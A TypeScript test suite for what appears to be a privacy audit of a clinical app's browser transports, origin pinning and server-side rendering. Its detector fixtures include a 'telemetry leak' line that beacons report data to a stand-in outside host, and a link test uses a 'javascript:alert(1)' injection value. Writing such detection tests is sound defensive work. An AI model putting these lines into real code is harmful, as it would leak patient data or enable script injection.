import test,{after} from 'node:test';
import assert from 'node:assert/strict';
import {readFileSync,writeFileSync} from 'node:fs';
import {execFileSync} from 'node:child_process';
import {inventory,analyze,assertProductionUnchanged} from '../../scripts/audit4g3/inventory';
import {RouteHarness,requireLocal,USER_A} from './helpers/route-harness';
import {requestPrimaryClinical} from '../../lib/clinical/browser-transport';
import {requestBrowserLearn} from '../../lib/learn/browser-transport';
import {requestResource} from '../../lib/library/browser-transport';
import {requestSupporting} from '../../lib/supporting/browser-transport';
import {requestPrivileged} from '../../lib/developer-database/browser-transport';
import {requestBecqi} from '../../lib/becqi/browser-transport';
const marker='audit_case_alpha',evidence:any[]=[];
const session=async()=>({data:{session:{access_token:'synthetic-private-audit-token',user:{id:USER_A}}},error:null});
const deps=(fetch:typeof globalThis.fetch,apiOrigin:string|undefined='https://backend.invalid')=>({apiOrigin:apiOrigin as string|undefined,pageOrigin:'https://frontend.invalid',getSession:session,fetch});
const pricing={model:'audit-model',effectiveFrom:'2026-10-01T00:00:00Z',input:2,cachedInput:.5,output:8,backfill:false};
const senders:Record<string,(d:any,s:AbortSignal)=>Promise<unknown>>={
 review:(d,s)=>requestPrimaryClinical({operation:'review',report:marker+' synthetic report content',options:{secondLook:true,majorEditsOnly:true}},'synthetic_trace',s,USER_A,{},d),
 learn:(d,s)=>requestBrowserLearn([marker],s,USER_A,d),
 saved:(d,s)=>requestResource('topics','POST',{topicKey:marker,title:'Synthetic topic',description:marker},s,USER_A,d),
 supporting:(d,s)=>requestSupporting('search',{query:marker},{expectedUserId:USER_A,signal:s},d),
 developer:(d,s)=>requestPrivileged('modelPricing','POST',pricing,USER_A,s,d),
 becqi:(d,s)=>requestBecqi(JSON.stringify({question:marker}),s,USER_A,d),
};
test('Audit production source unchanged and independent inventory exact',()=>{
 assert.ok(assertProductionUnchanged()===272);const current=inventory(),saved=JSON.parse(readFileSync('docs/azure-migration/audit-4g3/source-inventory.json','utf8'));assert.deepEqual(current,saved);assert.equal(current.routes.filter(r=>r.entry==='route.ts').length,16);assert.equal(current.sourceFiles,239);
 assert.match(execFileSync(process.execPath,['scripts/migration-pricing-fingerprints.mjs'],{encoding:'utf8'}),/284 paths/);assert.match(execFileSync(process.execPath,['scripts/audit4g3/checkpoint.mjs'],{encoding:'utf8'}),/byte-preserved historical manifests/);
});
for(const [name,source,runtime,kind]of [
 ['relative report request',`fetch('/api/review',{body:report})`,'browser','relative-api'],
 ['dynamic destination',`fetch(userEndpoint,{body:report})`,'browser','dynamic-or-external-transport'],
 ['server clinical model',`client.responses.create({input:report})`,'server','server-model-call'],
 ['SSR clinical retrieval',`db.from('saved_topics').select('*')`,'server','server-database-effect'],
 ['server persistence',`db.from('clinical').insert({report})`,'server','server-database-effect'],
 ['URL report parameter',`url.searchParams.set('report', report)`,'browser','url-context-review'],
 ['telemetry leak',`navigator.sendBeacon('https://unapproved.invalid', report)`,'browser','dynamic-or-external-transport'],
 ['alternate transport',`new WebSocket(endpoint)`,'browser','alternate-transport'],
 ['server action',`async function save(){'use server';return report}`,'server','server-action'],
] as const)test('Audit adversarial AST guard detects '+name,()=>assert.ok(analyze(source,'fixture.ts',runtime).some(i=>i.kind===kind)));
for(const [family,send]of Object.entries(senders)){
 test('Audit '+family+' origin failure never falls back',async()=>{
  for(const origin of [undefined,'https://frontend.invalid','https://backend.invalid/path','http://unapproved.invalid']){let calls=0;const configured=deps(async()=>{calls++;throw Error('Unexpected request');});configured.apiOrigin=origin;await assert.rejects(send(configured,new AbortController().signal));assert.equal(calls,0);}
 });
 for(const status of [401,403,503])test('Audit '+family+' '+status+' keeps fixed backend and no replay',async()=>{
  let calls=0;await assert.rejects(send(deps(async(url,init)=>{calls++;assert.equal(new URL(String(url)).origin,'https://backend.invalid');assert.equal(init?.credentials,'omit');assert.equal(init?.redirect,'error');assert.equal(init?.cache,'no-store');assert.ok((init?.headers as any).Authorization);return Response.json({error:{message:marker}},{status});}),new AbortController().signal),e=>!String(e).includes(marker)&&!String(e).includes('synthetic-private-audit-token'));assert.equal(calls,1);
 });
 test('Audit '+family+' malformed response and connection failure do not replay',async()=>{
  for(const mode of ['malformed','refused']){let calls=0;await assert.rejects(send(deps(async()=>{calls++;if(mode==='refused')throw Error(marker);return new Response('{',{headers:{'Content-Type':'application/json'}});}),new AbortController().signal));assert.equal(calls,1);}
 });
}
const h=new RouteHarness().install();h.tables.allowed_users[0].can_manage_second_look_catalog=true;h.identity!.app_metadata={provider:'google'};
h.stubModule('next/navigation',{redirect:()=>{throw Error('REDIRECT');},notFound:()=>{throw Error('NOT_FOUND');}});
for(const [path,name]of [['./components/BecquerelApp.tsx','BecquerelApp'],['./components/ProfileWorkspace.tsx','ProfileWorkspace'],['./components/DeveloperAnalyticsWorkspace.tsx','DeveloperAnalyticsWorkspace'],['./components/DeveloperClinicalWorkspace.tsx','DeveloperClinicalWorkspace']])h.stubModule(path,{[name]:function ClientBoundary(){}});
after(async()=>{await h.close();writeFileSync('/tmp/4g3-deterministic-evidence.json',JSON.stringify(evidence,null,2)+'\n');});
for(const path of ['revisions/page.tsx','profile/layout.tsx','developer/analytics/page.tsx','developer/costs/page.tsx','developer/system/page.tsx','developer/database/[section]/page.tsx'])test('Audit executed SSR projections '+path,async()=>{
 h.calls=[];const entry=requireLocal('./app/'+path).default,result=await entry({children:null,params:Promise.resolve({section:'learn'}),searchParams:Promise.resolve({q:marker,range:marker})});const serialized=JSON.stringify(result),present=serialized.includes(marker),developer=path.startsWith('developer/');assert.equal(present,developer);assert.ok(h.calls.every(c=>['allowed_users','profiles','user_preferences'].includes(c.table)));evidence.push({test:'SSR projection',path,markerSerialized:present,finding:developer?'F002':null,source:'executed production server entry; client boundary replaced only'});
});
test('Audit raw-error logging demonstrates legacy Second Look sink; backend supplies sanitizer',async()=>{
 const {applySecondLookPhase1Safely}=requireLocal('./lib/second-look/phase1.ts'),logs:any[]=[];const old=console.error;console.error=(...args)=>logs.push(args);
 try{await applySecondLookPhase1Safely({secondLook:[{}]},{report:marker,userId:USER_A,requestId:'synthetic'},async()=>{throw Error(marker);});assert.ok(logs.some(args=>args.some((x:any)=>String(x).includes(marker))));const sanitized:any[]=[];logs.length=0;await applySecondLookPhase1Safely({secondLook:[{}]},{report:marker,userId:USER_A,requestId:'synthetic'},async()=>{throw Error(marker);},{onError:()=>sanitized.push('safe-code')});assert.equal(logs.length,0);assert.equal(sanitized.length,1);evidence.push({finding:'F005',rawErrorMarkerAtLegacySink:true,backendCallbackSuppressedRawSink:true});}finally{console.error=old;}
});
test('Audit authenticated saved free-text persistence is not de-identification',async()=>{
 const {savedResources}=requireLocal('./lib/library/saved-resources.ts'),response=await savedResources('topics','POST',{topicKey:marker,title:'Synthetic topic',description:marker},USER_A,new AbortController().signal);assert.equal(response.status,200);assert.ok(h.tables.saved_topics.some(r=>r.description===marker));evidence.push({finding:'F004',syntheticDescriptionPersisted:true,ownerEnforced:USER_A===h.tables.saved_topics.at(-1)?.user_id});
});
test('Audit old-client relative review still executes legacy provider and background ledger',async()=>{
 const before=h.providerCalls.length,response=await h.call('review',{report:marker+' synthetic findings sufficient length',options:{secondLook:false,majorEditsOnly:true}});assert.equal(response.status,200);await h.flush();assert.equal(h.providerCalls.length,before+1);assert.ok(h.calls.some(c=>c.table==='member_api_requests'));evidence.push({finding:'F008',legacyReviewStatus:response.status,providerInvoked:true,ledgerPersisted:true});
});
test('Audit external link helper validates scheme but retains arbitrary host and query',()=>{
 const {safeLink}=requireLocal('./components/BecqiMarkdown.tsx');assert.equal(safeLink('javascript:alert(1)'),null);assert.ok(safeLink('https://unapproved.invalid/?context='+marker)?.includes(marker));evidence.push({finding:'F003',unexpectedHTTPSHostAccepted:true,clinicalQueryRetained:true});
});
test('Audit real listening dispatcher covers nineteen families and reproduces shutdown CORS finding',()=>{
 const {resolve}=requireLocal('node:path');const output=execFileSync(process.execPath,['--conditions=react-server','--import',resolve('tests/migration/backend/loopback-preload.mjs'),'--import','tsx',resolve('tests/migration/audit4g3/http.ts')],{env:{PATH:process.env.PATH,NODE_ENV:'test',MOCK_AI:'true'},encoding:'utf8',timeout:20000});assert.match(output,/F009 reproduced/);
});
